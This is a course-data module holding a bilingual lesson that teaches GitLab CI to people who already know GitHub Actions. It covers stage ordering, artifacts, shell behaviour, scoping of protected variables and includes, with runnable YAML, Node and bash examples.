/**
 * jenkins-gitlab-ci — Chapter 6 — GitLab CI fundamentals / Chương 6 — GitLab CI căn bản
 * Soạn: Gemini Neon (agy gemini-4-neon-high) theo scratchpad agy-a-jenkins-gitlab-ci/BRIEF.md · máy đo kiem.mjs (output đối chiếu lần chạy thật, URL GET 200, link bài có thật, chống trùng DA-CO.md)
 * · soát kiến thức Gemini Carbon (agy gemini-4-carbon-high). Ghép bằng ghep.mjs 2026-12-08T16:53. GIỮ slug + title chương (seeder neo bằng chúng).
 */
import { SL } from './_slides.mjs';
export default {
  title: "Chapter 6 — GitLab CI fundamentals|||Chương 6 — GitLab CI căn bản",
  description: "Một tệp YAML, một runner, một pipeline.",
  lessons: [
    {
      title: "6.1 — If you took GitHub Actions: GitLab CI in ten minutes|||6.1 — Nếu đã học GitHub Actions: GitLab CI trong mười phút",
      slug: "jgc-6-1-neu-da-hoc-gha",
      type: "LESSON",
      isFreePreview: true,
      description: "Đối chiếu GitHub Actions với GitLab CI và chỉ ra chỗ khác về thứ tự stage, artifact, shell, biến và cách tái sử dụng bằng include/component.",
      content: `${SL('jgc-06-1')}
<div class="ml-en">
<span class="eyebrow">Chapter 6 · Lesson 6.1 · From GitHub Actions to GitLab CI</span>
<h2>GitLab CI is closer to GitHub Actions than Jenkins is, but ordering, files and variables follow different defaults</h2>
<p class="lead">This lesson answers: if you know GitHub Actions, what has to change in your head before you can read a <code>.gitlab-ci.yml</code>? Afterwards you can port a small workflow and name five places where a port that "looks the same" behaves differently: stage order, artifacts, the shell, variables and secrets, merge requests.</p>

<p>A first-week internship situation: the client project lives on GitLab. Your mentor says: "your GitHub pipeline has test and smoke, rebuild it here the same way". Both platforms use YAML (an indented configuration format) and both say <code>job</code>. Because they look alike, it is easy to carry your habits across unchanged, and that is where it goes wrong.</p>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-0-2-bon-tang">GitHub Actions 0.2 — Workflow, job, step, runner</a>: a workflow is a YAML file; each job is a machine boundary and shares no files unless you carry them over; steps in a job run one by one and stop at the first failure. This lesson does not re-teach those ideas, it only holds them up against GitLab CI.</p></div>

<h3>An analogy: the work board in a workshop</h3>
<p>Picture a workshop with a <strong>work board</strong> by the door. <code>.gitlab-ci.yml</code> is the plan for the day. A <strong>stage</strong> is a shift. A <strong>job</strong> is a work ticket pinned to the board. A <strong>runner</strong> is a casual worker: they <em>walk up to the board themselves</em>, ask whether a ticket matches their skills, and hand in the result. Tickets for the next shift are pinned only after every ticket of the previous shift finished well.</p>
<p>The runner will feel familiar: <a href="/courses/github-actions/learn?lessonSlug=ga-13-1-runner-hoat-dong">lesson 13.1</a> of that course also shows a runner pulling work. The unfamiliar part is the <em>shift</em>.</p>

<h3>The ten-minute card: what becomes what</h3>
<table>
<thead><tr><th>GitHub Actions</th><th>GitLab CI</th><th>The difference</th></tr></thead>
<tbody>
<tr><td>many files in <code>.github/workflows/</code></td><td>one <code>.gitlab-ci.yml</code> at the repository root</td><td>The path can be changed in project Settings. Split files with <code>include</code>.</td></tr>
<tr><td>workflow run</td><td>pipeline (one run of the whole line)</td><td>In GitLab the word <em>workflow</em> is a keyword for something else: <code>workflow:rules</code> decides whether a pipeline is created.</td></tr>
<tr><td>job</td><td>job (a top-level key of the file)</td><td>There is no parent <code>jobs:</code> key.</td></tr>
<tr><td><code>steps</code> / <code>run:</code></td><td><code>script:</code> (a list of commands)</td><td>One shell for the whole list. See below.</td></tr>
<tr><td>runner</td><td>runner</td><td>Same idea: the machine that takes work.</td></tr>
<tr><td><code>runs-on</code></td><td><code>tags</code></td><td>A runner must have every tag the job asks for.</td></tr>
<tr><td><code>needs</code></td><td><code>stages</code>, plus <code>needs</code> to take a shortcut</td><td>The default order follows stages.</td></tr>
<tr><td><code>actions/checkout</code></td><td>nothing to write</td><td>The runner fetches the code before <code>script</code>.</td></tr>
<tr><td><code>actions/setup-node</code></td><td><code>image: node:22</code></td><td>Pick a container image (a machine mould with tools preinstalled) instead of installing tools. Applies to runners that run jobs in containers (Docker, Kubernetes).</td></tr>
<tr><td><code>env</code></td><td><code>variables</code></td><td>Nearly one to one.</td></tr>
<tr><td><code>secrets.X</code></td><td>CI/CD variables (set in the UI)</td><td>Jobs already see them; nothing to declare in the file.</td></tr>
<tr><td><code>on:</code> and <code>if:</code></td><td><code>rules</code>, <code>workflow:rules</code></td><td>Covered in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-4-rules">lesson 6.4</a>.</td></tr>
<tr><td><code>uses:</code></td><td><code>include</code>, templates, components</td><td>Merges <em>configuration</em>, does not call a step.</td></tr>
<tr><td><code>upload-artifact</code> / <code>download-artifact</code></td><td><code>artifacts</code></td><td>Uploading is declared; downloading is automatic.</td></tr>
<tr><td><code>outputs</code> / <code>$GITHUB_OUTPUT</code></td><td><code>artifacts:reports:dotenv</code></td><td>Write <code>KEY=value</code> to a file and declare it as a dotenv report; later jobs get it as an environment variable.</td></tr>
<tr><td><code>continue-on-error: true</code></td><td><code>allow_failure: true</code></td><td>A failed job neither blocks later stages nor turns the pipeline red.</td></tr>
<tr><td>job-level <code>if: always()</code> / <code>if: failure()</code></td><td><code>when: always</code> / <code>when: on_failure</code></td><td>By default a job does not run when an earlier stage is red.</td></tr>
<tr><td><code>concurrency:</code></td><td><code>resource_group:</code></td><td>Jobs in the same group queue up, one running at a time (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">lesson 8.2</a>).</td></tr>
</tbody>
</table>
<p>A few pairs you will meet later, just learn their faces: <code>strategy.matrix</code> ↔ <code>parallel:matrix</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-1-needs-dag">lesson 7.1</a>), <code>cache</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-2-cache-artifacts">lesson 7.2</a>), <code>services</code> and cancelling old pipelines with <code>interruptible</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-5-services-lich">lesson 7.5</a>), <code>environment</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">lesson 8.2</a>). Time limits change too: a GitLab job follows the project setting, 60 minutes by default; override it with the <code>timeout</code> keyword.</p>

<h3>The path of one push</h3>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">push</span><span class="lz-d">GitLab reads .gitlab-ci.yml (and every included file) from that commit.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">pipeline created</span><span class="lz-d">Jobs are placed into stages. First-stage jobs are pending (waiting to be taken).</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">the runner asks</span><span class="lz-d">The runner calls out to GitLab and takes a job whose tags match.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">the job runs</span><span class="lz-d">Fetch code, download artifacts, run before_script + script, then after_script.</span></div>
<div class="lz-step"><span class="lz-k">Step 5</span><span class="lz-t">next stage</span><span class="lz-d">Opens only when the previous stage succeeded, except for jobs with needs or their own conditions.</span></div>
</div>
<p><code>before_script</code> holds setup commands that run before <code>script</code>; <code>after_script</code> runs last. Both are detailed in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-2-gitlab-ci-yml">lesson 6.2</a>, and the runner types in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-3-runner">lesson 6.3</a>.</p>
<p><strong>About fetching code.</strong> No <code>checkout</code> is needed, but what you get is usually a <em>shallow clone</em> (only the latest few commits). According to the docs, a newly created project has a default depth of 20. If a command needs the full history (for instance computing a version from tags), set the variable <code>GIT_DEPTH: "0"</code>.</p>

<h3>stages: an implicit "needs"</h3>
<p>In GitHub Actions, jobs without <code>needs</code> run in parallel (covered in <a href="/courses/github-actions/learn?lessonSlug=ga-2-2-needs">lesson 2.2</a>). In GitLab every job belongs to a stage. Jobs in the same stage run in parallel. A later-stage job <em>implicitly waits for all</em> jobs of the earlier stages. If one job fails, later stages do not start.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">stage test</span><span class="lz-v">all jobs in this layer run together if there are enough runners</span></div>
<div class="lz-layer"><span class="lz-k">stage smoke</span><span class="lz-v">waits for the WHOLE test layer to succeed (an implicit "needs: every job above")</span></div>
<div class="lz-layer"><span class="lz-k">stage notify</span><span class="lz-v">waits for both test and smoke</span></div>
</div>
<p>Two defaults to memorise. Without a <code>stages</code> list, GitLab uses <code>.pre</code>, <code>build</code>, <code>test</code>, <code>deploy</code>, <code>.post</code>. A job without <code>stage</code> goes into <code>test</code>. Here is a "quick" port of a three-job workflow chained with <code>needs</code>. The original, <code>ci.yml</code> (checked with actionlint, a workflow linter):</p>
<pre><code class="language-yaml">name: ci
on: [push]
permissions:
  contents: read
env:
  PORT: "3000"
jobs:
  test:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 22
      - run: ./ci/test.sh
  smoke:
    needs: test
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 22
      - run: ./ci/smoke.sh &gt; smoke.log 2&gt;&amp;1
      - uses: actions/upload-artifact@v4
        if: always()
        with:
          name: smoke-log
          path: smoke.log
  notify:
    needs: smoke
    runs-on: ubuntu-24.04
    steps:
      - run: echo "pipeline xong"</code></pre>
<p>The author copies the commands and drops <code>needs</code> because "GitLab runs things in order anyway". The file <code>port-voi.gitlab-ci.yml</code> ("hasty port"):</p>
<pre><code class="language-yaml">default:
  image: node:22
  tags: [jgc-lab]

test:
  script:
    - ./ci/test.sh

smoke:
  script:
    - ./ci/smoke.sh &gt; smoke.log 2&gt;&amp;1
  artifacts:
    when: always
    paths: [smoke.log]
    expire_in: 1 week

notify:
  script:
    - echo "pipeline xong"</code></pre>
<p>The YAML is perfectly fine. The ordering is gone. To see it, create <code>jgc-lab/b61</code> and save the program <code>01-ke-hoach.mjs</code> there. You need Node 22 or newer and the <code>js-yaml</code> package installed in <code>jgc-lab</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a>). The program <em>simulates</em> a few documented rules; it is not GitLab. Its output is written in Vietnamese: "chạy CÙNG LÚC" means "run AT THE SAME TIME", "không có gì" means "nothing", "của" means "from".</p>
<pre><code class="language-javascript">// SIMULATION of the run plan: which jobs share a wave, who receives whose artifacts.
// Usage: node 01-ke-hoach.mjs &lt;a .gitlab-ci.yml file&gt;
import fs from 'node:fs';
import yaml from 'js-yaml';

const tep = process.argv[2] ?? '.gitlab-ci.yml';
const y = yaml.load(fs.readFileSync(tep, 'utf8'));
console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (stages, needs, dependencies)');
console.log(&#96;tệp: &#36;{tep}&#96;);

const danhRieng = ['stages', 'default', 'variables', 'include', 'workflow'];
const stages = ['.pre', ...(y.stages ?? ['build', 'test', 'deploy']), '.post'];
const jobs = Object.entries(y)
  .filter(([ten]) =&gt; !danhRieng.includes(ten) &amp;&amp; !ten.startsWith('.'))
  .map(([ten, j]) =&gt; ({ ten, ...j, stage: j.stage ?? 'test' })); // no stage written =&gt; "test"

for (const s of stages) {
  const trong = jobs.filter((j) =&gt; j.stage === s);
  if (!trong.length) continue;
  console.log(&#96;stage &#36;{s}: &#36;{trong.map((j) =&gt; j.ten).join(' + ')}&#36;{trong.length &gt; 1 ? '   (chạy CÙNG LÚC nếu đủ runner)' : ''}&#96;);
}
console.log('artifact mỗi job tự tải về:');
for (const j of jobs) {
  const truoc = jobs.filter((k) =&gt; stages.indexOf(k.stage) &lt; stages.indexOf(j.stage));
  const needs = j.needs?.map((n) =&gt; (typeof n === 'string' ? { job: n } : n));
  let nguon = needs
    ? needs.filter((n) =&gt; n.artifacts !== false).map((n) =&gt; jobs.find((k) =&gt; k.ten === n.job))
    : truoc;
  if (j.dependencies) nguon = nguon.filter((k) =&gt; j.dependencies.includes(k.ten));
  const tepNhan = nguon.flatMap((k) =&gt; (k.artifacts?.paths ?? []).map((p) =&gt; &#96;&#36;{p} (của &#36;{k.ten})&#96;));
  console.log(&#96;  &#36;{j.ten.padEnd(7)}&lt;- &#36;{tepNhan.join(', ') || 'không có gì'}&#96;);
}</code></pre>
<p>The fixed version, <code>.gitlab-ci.yml</code>, declares the order with three stages:</p>
<pre><code class="language-yaml">stages: [test, smoke, notify]

default:
  image: node:22
  tags: [jgc-lab]

variables:
  PORT: "3000"

test:
  stage: test
  script:
    - ./ci/test.sh

smoke:
  stage: smoke
  script:
    - ./ci/smoke.sh &gt; smoke.log 2&gt;&amp;1
  artifacts:
    when: always
    paths: [smoke.log]
    expire_in: 1 week

notify:
  stage: notify
  script:
    - echo "pipeline xong"</code></pre>
<p>Run it twice, once per file:</p>
<pre><code class="language-bash">node 01-ke-hoach.mjs port-voi.gitlab-ci.yml
node 01-ke-hoach.mjs .gitlab-ci.yml</code></pre>
<p>Real output on the authoring machine (macOS arm64, Node 26.8.1):</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (stages, needs, dependencies)
tệp: port-voi.gitlab-ci.yml
stage test: test + smoke + notify   (chạy CÙNG LÚC nếu đủ runner)
artifact mỗi job tự tải về:
  test   &lt;- không có gì
  smoke  &lt;- không có gì
  notify &lt;- không có gì
MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (stages, needs, dependencies)
tệp: .gitlab-ci.yml
stage test: test
stage smoke: smoke
stage notify: notify
artifact mỗi job tự tải về:
  test   &lt;- không có gì
  smoke  &lt;- không có gì
  notify &lt;- smoke.log (của smoke)</div>
<p>First half: all three jobs fall into <code>test</code> and run together. "pipeline xong" (pipeline finished) may be printed while tests are still running. If the third job were a deploy rather than an <code>echo</code>, you would have just deployed untested code. The simulation ignores <code>rules</code>, free runners and durations.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — "jobs run in the order I wrote them".</strong> The order of jobs in the file decides nothing. Only <code>stages</code> and <code>needs</code> do. Avoid it: always declare <code>stages</code>, give every job a <code>stage</code>, and before merging open the pipeline graph to see which jobs share a column.</p></div>
<p><strong>What if one job should not wait for the whole shift?</strong> That is what <code>needs</code> is for: "when dish A is done, start dish B now". A job with <code>needs</code> runs when the named jobs have finished, even within the same stage. You already ran a timing simulation of both styles in the <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-8-bat-dau-tai-day">opening lesson</a>; designing a DAG (a dependency graph with no cycles) is left to lesson 7.1.</p>

<h3>Artifacts: GitHub makes you download, GitLab downloads for you</h3>
<p>Look at the second half of the output: <code>notify</code> receives <code>smoke.log</code> although nothing asked for it. By default a job downloads <em>all</em> artifacts (result files that are kept) from jobs in earlier stages. On GitHub, without <code>download-artifact</code> you get nothing.</p>
<table>
<thead><tr><th>What the receiving job writes</th><th>It receives artifacts from</th></tr></thead>
<tbody>
<tr><td>nothing</td><td>every job in earlier stages</td></tr>
<tr><td><code>dependencies: []</code></td><td>no job</td></tr>
<tr><td><code>dependencies: [smoke]</code></td><td>only <code>smoke</code></td></tr>
<tr><td><code>needs: [smoke]</code></td><td>only the jobs listed in <code>needs</code></td></tr>
</tbody>
</table>
<p>Two more details. By default artifacts are uploaded only when the job <em>succeeds</em>; to keep the log of a failed run add <code>when: always</code>, like <code>if: always()</code> in the original. And <code>expire_in</code> sets a deletion date so the disk does not slowly fill. The docs also advise against combining <code>needs</code> and <code>dependencies</code> in one job.</p>

<h3>Three common snags when porting: passing values, running on failure, one deploy at a time</h3>
<p>The last four rows of the ten-minute card are easier to follow in one file. The names and commands here are examples:</p>
<pre><code class="language-yaml">stages: [build, test, deploy, notify]

build:
  stage: build
  script:
    - echo "APP_VERSION=1.4.$CI_PIPELINE_IID" &gt; build.env
  artifacts:
    reports:
      dotenv: build.env

audit:
  stage: test
  script:
    - npm audit
  allow_failure: true

deploy:
  stage: deploy
  script:
    - echo "deploy $APP_VERSION"
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
  environment: production
  resource_group: production

notify_failure:
  stage: notify
  script:
    - echo "pipeline hong"
  when: on_failure</code></pre>
<p>(This block has not been run on GitLab; only its YAML syntax was read back with js-yaml. "pipeline hong" means "pipeline broken".)</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">build</span><span class="lz-t">write the value</span><span class="lz-d">Writes APP_VERSION=... into build.env and hands it in as a dotenv report.</span></div>
<div class="lz-step"><span class="lz-k">test</span><span class="lz-t">audit may fail</span><span class="lz-d">If npm audit fails, the pipeline still carries on.</span></div>
<div class="lz-step"><span class="lz-k">deploy</span><span class="lz-t">read it, queue up</span><span class="lz-d">Sees APP_VERSION; waits if another deploy holds the production group.</span></div>
<div class="lz-step"><span class="lz-k">notify</span><span class="lz-t">only on failure</span><span class="lz-d">Runs when at least one job in an earlier stage failed.</span></div>
</div>
<p><strong>Passing values.</strong> On GitHub you write to <code>$GITHUB_OUTPUT</code>, declare job <code>outputs</code> and read <code>needs.build.outputs.…</code>. On GitLab the receiving job declares nothing: by default it gets the dotenv variables of all jobs in earlier stages. If the receiving job has <code>needs</code> or <code>dependencies</code>, it only gets them from the listed jobs; <code>dependencies: []</code> means none. These variables cannot be used in <code>rules</code>, and people who can view the pipeline may read the file, so keep secrets out of it.</p>
<p><strong>Running on failure.</strong> The <code>notify</code> job in the fixed version (the three-stage <code>.gitlab-ci.yml</code>) runs only when the earlier stages succeeded. To always report, add <code>when: always</code>; to report only breakage, use <code>when: on_failure</code>. A failed job with <code>allow_failure: true</code> does not count as a failure, so it does not trigger <code>on_failure</code>. In the example above, if only <code>audit</code> is red, <code>notify_failure</code> does not run.</p>
<p><strong>One deploy at a time.</strong> <code>resource_group: production</code> makes jobs with the same group name wait for each other, even across pipelines. One difference: by default GitHub keeps only one pending run in a group and cancels the older pending one, whereas GitLab lets the jobs wait their turn and by default does not promise creation order (<code>unordered</code> mode). <code>interruptible</code> is a different matter: it cancels old pipelines that became redundant. Ordering and how to pick a mode are in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">lesson 8.2</a>.</p>

<h3>script: one shell, not one shell per step</h3>
<p>On GitHub every step runs in its own process; a <code>cd</code> or <code>export</code> in one step is gone in the next. On GitLab, <code>before_script</code> and <code>script</code> are concatenated and run in <em>one</em> shell. <code>after_script</code> runs in a completely separate shell.</p>
<p>The shell flags differ too. On Linux a <code>run:</code> step without <code>shell</code> uses <code>bash -e {0}</code>, so there is no <code>pipefail</code> (the flag that makes a whole <code>|</code> chain count as failed when a command in the middle fails). The GitLab Runner source code turns on <code>errexit</code>, and turns on <code>pipefail</code> if the shell supports it. <code>02-shell.sh</code> shows both points with real bash:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# The same commands run two ways. NOT a real runner: just bash on your machine.
set -uo pipefail
goc="$(mktemp -d "$PWD/tam-sh.XXXXXX")"
trap 'rm -rf "$goc"' EXIT
mkdir "$goc/web"
cd "$goc" || exit 1

b1='cd web; export MOI_TRUONG=staging'
# shellcheck disable=SC2016 # on purpose: the CHILD shell expands the variables
b2='echo "thu muc: $(basename "$PWD") | MOI_TRUONG=&#36;{MOI_TRUONG:-trong}"'

echo "== Kiểu GitHub Actions: mỗi run: là một tiến trình shell mới"
bash -e -c "$b1"
bash -e -c "$b2" | sed "s/$(basename "$goc")/thu-muc-goc/"

echo "== Kiểu GitLab CI: before_script + script nối vào MỘT shell"
bash -e -c "$b1
$b2"

echo "== after_script của GitLab: lại là shell mới"
bash -e -c "$b2" | sed "s/$(basename "$goc")/thu-muc-goc/"

echo "== Lệnh hỏng nằm trước dấu |"
bash -e -c 'false | cat; echo "bash -e: đi tiếp"'
echo "mã thoát: $?"
bash -eo pipefail -c 'false | cat; echo "bash -eo pipefail: đi tiếp"'
echo "mã thoát: $?"</code></pre>
<p>Run <code>chmod +x 02-shell.sh &amp;&amp; ./02-shell.sh</code> (Windows: use WSL). The output is in Vietnamese: "thu muc" is "folder", "trong" is "empty", "đi tiếp" is "carried on", "mã thoát" is "exit code".</p>
<div class="out">== Kiểu GitHub Actions: mỗi run: là một tiến trình shell mới
thu muc: thu-muc-goc | MOI_TRUONG=trong
== Kiểu GitLab CI: before_script + script nối vào MỘT shell
thu muc: web | MOI_TRUONG=staging
== after_script của GitLab: lại là shell mới
thu muc: thu-muc-goc | MOI_TRUONG=trong
== Lệnh hỏng nằm trước dấu |
bash -e: đi tiếp
mã thoát: 0
mã thoát: 1</div>
<p>The last lines: the same failing command before a <code>|</code>, <code>bash -e</code> carries on with code 0, while with <code>pipefail</code> it stops with code 1. So a step that is green on GitHub can turn red on GitLab. Usually that is good news: the bug was already there and now it shows. Exit codes were measured in <a href="/courses/github-actions/learn?lessonSlug=ga-2-4-buoc-ma-thoat">GitHub Actions 2.4</a>.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — "after_script can use the variable I just exported".</strong> It cannot. It is a new shell: exported variables, aliases and functions from <code>script</code> do not follow. Avoid it: to pass a value, write it to a file in the project folder and read it back, or declare it under <code>variables</code>.</p></div>

<h3>Variables and secrets: the job already sees them</h3>
<p>On GitHub a secret reaches a step only when you declare it, usually through <code>env:</code> or <code>with:</code>. On GitLab, variables set under <strong>Settings → CI/CD → Variables</strong> become environment variables of <em>every job</em> by default. Convenient, but an unknown script in a test job can read them too. The first two settings to know:</p>
<ul>
<li><strong>Protected</strong>: the variable exists only in pipelines running on protected branches or tags. Like a key handed only to the production shift.</li>
<li><strong>Environment scope</strong>: the variable only reaches jobs that declare the matching <code>environment</code>.</li>
</ul>
<p>Two terms just used. <strong>Protected branches</strong> are configured under <strong>Settings → Repository → Branch rules</strong> (older GitLab versions label it Protected branches): they restrict who may push and merge into that branch; the default branch is usually protected already. <strong><code>environment: production</code></strong> is a label on a job saying where it deploys to (taught in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">lesson 8.2</a>).</p>
<div class="callout danger"><p><strong>Environment scope does not stop anyone by itself.</strong> It only makes a job receive the right variable. If the variable is not protected, anyone who can edit <code>.gitlab-ci.yml</code> on any branch just writes <code>environment: production</code> and their job receives it. To actually block that, add <strong>Protected</strong> together with protected branches.</p></div>
<p>The simulation below has three fake variables and three jobs:</p>
<pre><code class="language-javascript">// SIMULATION: which variables a job can see. All entries are FAKE.
console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/variables');
const khoBien = [
  { ten: 'API_URL', protected: false, scope: '*' },
  { ten: 'DEPLOY_KEY', protected: true, scope: '*' },
  { ten: 'DB_PASSWORD', protected: true, scope: 'production' },
];
// Two rules kept: protected only reaches protected branches/tags; scope must match the job environment
const thay = (job) =&gt; khoBien
  .filter((b) =&gt; !b.protected || job.nhanhBaoVe)
  .filter((b) =&gt; b.scope === '*' || b.scope === job.environment)
  .map((b) =&gt; b.ten);

for (const job of [
  { ten: 'test trên nhánh feature/x', nhanhBaoVe: false },
  { ten: 'test trên main (bảo vệ)', nhanhBaoVe: true },
  { ten: 'deploy production trên main', nhanhBaoVe: true, environment: 'production' },
]) {
  console.log(&#96;&#36;{job.ten.padEnd(29)}-&gt; &#36;{thay(job).join(', ')}&#96;);
}</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/variables
test trên nhánh feature/x    -&gt; API_URL
test trên main (bảo vệ)      -&gt; API_URL, DEPLOY_KEY
deploy production trên main  -&gt; API_URL, DEPLOY_KEY, DB_PASSWORD</div>
<p>Read the middle line of the output ("trên main (bảo vệ)" means "on main (protected)"): the <em>test</em> job on <code>main</code> still sees <code>DEPLOY_KEY</code>, because that variable is protected but its scope is <code>*</code>. Protected filters by branch; it does not tell a test job from a deploy job.</p>
<p>The simulation ignores group and instance variables, wildcards in scopes and precedence. Hiding values in logs (<em>masked</em>) has its own conditions and limits, covered in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">lesson 7.4</a>.</p>
<p>Built-in variable names change as well:</p>
<table>
<thead><tr><th>GitHub Actions</th><th>GitLab CI</th><th>Remember</th></tr></thead>
<tbody>
<tr><td><code>GITHUB_SHA</code></td><td><code>CI_COMMIT_SHA</code></td><td>The commit. 8-character form: <code>CI_COMMIT_SHORT_SHA</code>.</td></tr>
<tr><td><code>GITHUB_REF_NAME</code></td><td><code>CI_COMMIT_REF_NAME</code></td><td>Branch or tag name.</td></tr>
<tr><td><code>github.event_name</code></td><td><code>CI_PIPELINE_SOURCE</code></td><td>Why the pipeline was created.</td></tr>
<tr><td><code>GITHUB_WORKSPACE</code></td><td><code>CI_PROJECT_DIR</code></td><td>The folder holding the code.</td></tr>
<tr><td><code>GITHUB_TOKEN</code></td><td><code>CI_JOB_TOKEN</code></td><td>The job's pass; the permissions are not the same.</td></tr>
<tr><td><code>GITHUB_RUN_NUMBER</code></td><td><code>CI_PIPELINE_IID</code></td><td>A per-project counter (roughly equivalent).</td></tr>
</tbody>
</table>
<div class="callout warn"><p><strong><code>CI_COMMIT_BRANCH</code> is not always there:</strong> it is absent in merge request pipelines (a merge request is like a pull request) and in tag pipelines. A condition built on it silently fails to match.</p></div>

<h3>A merge request does not get its own pipeline by itself</h3>
<p>A workflow with <code>on: pull_request</code> runs for pull requests. For GitLab to run a merge request pipeline, the file <em>must have</em> configuration that allows jobs or the pipeline to run for merge request events. The clear, recommended way is <code>rules</code> or <code>workflow:rules</code> with <code>CI_PIPELINE_SOURCE == "merge_request_event"</code>. Write nothing and you only get branch and tag pipelines. Write it badly and you easily get two pipelines for one push; lesson 6.4 shows how to avoid that.</p>

<h3>No action calls: include, templates, components</h3>
<p>On GitHub, for a hard part you find an action in the Marketplace and <code>uses:</code> it as a <em>step</em>. GitLab goes another way: <code>include</code> pulls in more <em>configuration</em> from elsewhere and merges it into your file. What gets added is jobs and settings, not a step sitting between your commands.</p>
<p>Analogy: an action is a bought part bolted onto your line; an include is photocopying a few pages of company procedure and clipping them into today's plan.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">include:local / include:project</div><div class="lz-nsub">A file in the same repository, or in another company project (pinned with ref).</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">include:template / include:remote</div><div class="lz-nsub">A template shipped by GitLab, or a file fetched from a URL.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">include:component</div><div class="lz-nsub">A component: a reusable configuration unit with versions and inputs (parameters).</div></div></div>
</div>
<p>GitLab has a <strong>CI/CD Catalog</strong> (a list of projects with published components) for finding reusable pieces. Its purpose is close to the Marketplace, but what you take is still pipeline configuration. An example fragment with made-up project names:</p>
<pre><code class="language-yaml">include:
  - local: /ci/lint.yml
  - project: nhom-nen-tang/ci-templates
    ref: v1.4.0
    file: /node/test.yml
  - component: $CI_SERVER_FQDN/nhom-nen-tang/ci-components/node-smoke@1.0.0
    inputs:
      stage: smoke</code></pre>
<p>(This block is not run in the lesson — it needs GitLab and those projects to exist; only the YAML syntax was read back with js-yaml.) A component can be pinned to a commit SHA, a tag, a branch name or <code>~latest</code>. Merging, <code>extends</code> and anchors are in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-3-tai-su-dung">lesson 7.3</a>; the GitHub counterpart of this reuse idea is the <a href="/courses/github-actions/learn?lessonSlug=ga-12-1-reusable-workflow">reusable workflow</a>.</p>
<div class="callout danger"><p><strong>The attacker's view.</strong> Configuration pulled from outside runs next to your secrets. In March 2025 the popular action <code>tj-actions/changed-files</code> was injected with code that exposed secrets in CI logs (CVE-2025-30066). That happened on GitHub, but the lesson is identical for <code>include:remote</code> or a component set to <code>~latest</code>: whoever can change the content at the other end can change your pipeline. Defence: only take from sources you trust, pin a specific version (a SHA is strongest), read the content before upgrading.</p></div>

<h3>Check the syntax before pushing</h3>
<pre><code class="language-javascript">// Kiểm cú pháp các tệp của bài: actionlint, js-yaml, shellcheck.
import fs from 'node:fs';
import { execFileSync } from 'node:child_process';
import yaml from 'js-yaml';

execFileSync('actionlint', ['ci.yml']);
console.log('actionlint ci.yml: không có lỗi');
for (const t of ['port-voi.gitlab-ci.yml', '.gitlab-ci.yml', 'vi-du-include.yml', 'vi-du-chuyen-job.yml']) {
  console.log(&#96;js-yaml &#36;{t}: &#36;{Object.keys(yaml.load(fs.readFileSync(t, 'utf8'))).join(', ')}&#96;);
}
execFileSync('shellcheck', ['02-shell.sh']);
console.log('shellcheck 02-shell.sh: không có lỗi');</code></pre>
<div class="out">actionlint ci.yml: không có lỗi
js-yaml port-voi.gitlab-ci.yml: default, test, smoke, notify
js-yaml .gitlab-ci.yml: stages, default, variables, test, smoke, notify
js-yaml vi-du-include.yml: include
js-yaml vi-du-chuyen-job.yml: stages, build, audit, deploy, notify_failure
shellcheck 02-shell.sh: không có lỗi</div>
<p>("không có lỗi" means "no errors".) js-yaml only proves the files are readable YAML. It does <em>not</em> know which GitLab keywords are right or wrong. That is the job of CI Lint on GitLab (lesson 6.2).</p>
<p>Now run the fixed version on your GitLab.com project with your local runner (set up in lesson 0.1):</p>
<pre><code class="language-bash">cd jgc-lab/labflow
git switch -c thu-6-1
cp ../b61/.gitlab-ci.yml .gitlab-ci.yml
git commit -am "ci: them stage notify, giu smoke.log"
git push origin thu-6-1      <span class="tok-comment"># remote set up in lesson 0.1; check with git remote -v</span></code></pre>
